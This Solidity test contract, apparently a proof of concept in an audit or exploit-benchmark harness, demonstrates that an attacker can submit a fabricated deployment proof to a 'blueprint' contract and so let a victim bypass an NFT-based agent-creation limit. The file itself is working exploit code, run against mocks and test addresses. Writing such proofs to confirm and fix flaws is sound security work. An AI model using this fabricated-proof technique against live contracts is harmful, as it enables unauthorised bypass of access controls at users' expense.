// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_306_L11_r1 is ExhibitHarness {
    address private constant ATTACKER = address(0xBEEF);
    address private constant VICTIM = address(0xCAFE);

    MockERC721 private nft;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(VICTIM, 1);

        (bytes32 pid, bytes32 reqId) = _victimCreateDeployment();
        _attackerSubmitFabricatedProof(pid, reqId);

        assertEq(
            keccak256(bytes(blueprint.getDeploymentProof(reqId))),
            keccak256(bytes("fabricated-proof")),
            "proof not stored"
        );

        _victimCreateAgent(bytes32(uint256(0x5678)));

        bool bypassed;
        vm.startPrank(VICTIM);
        try blueprint.createAgentWithNFT(
            bytes32(uint256(0x9abc)), "proposal", address(0), "server", 1
        ) {
            bypassed = true;
        } catch {
            bypassed = false;
        }
        vm.stopPrank();

        assertTrue(bypassed, "fabricated proof does not bypass NFT limit");
    }

    function _victimCreateDeployment() private returns (bytes32 pid, bytes32 reqId) {
        pid = bytes32(uint256(0x1234));
        vm.startPrank(VICTIM);
        reqId = blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "server");
        vm.stopPrank();
    }

    function _attackerSubmitFabricatedProof(bytes32 pid, bytes32 reqId) private {
        vm.startPrank(ATTACKER);
        blueprint.submitDeploymentRequest(pid, reqId);
        blueprint.submitProofOfDeployment(pid, reqId, "fabricated-proof");
        vm.stopPrank();
    }

    function _victimCreateAgent(bytes32 pid) private {
        vm.startPrank(VICTIM);
        blueprint.createAgentWithNFT(pid, "proposal", address(0), "server", 1);
        vm.stopPrank();
    }
}
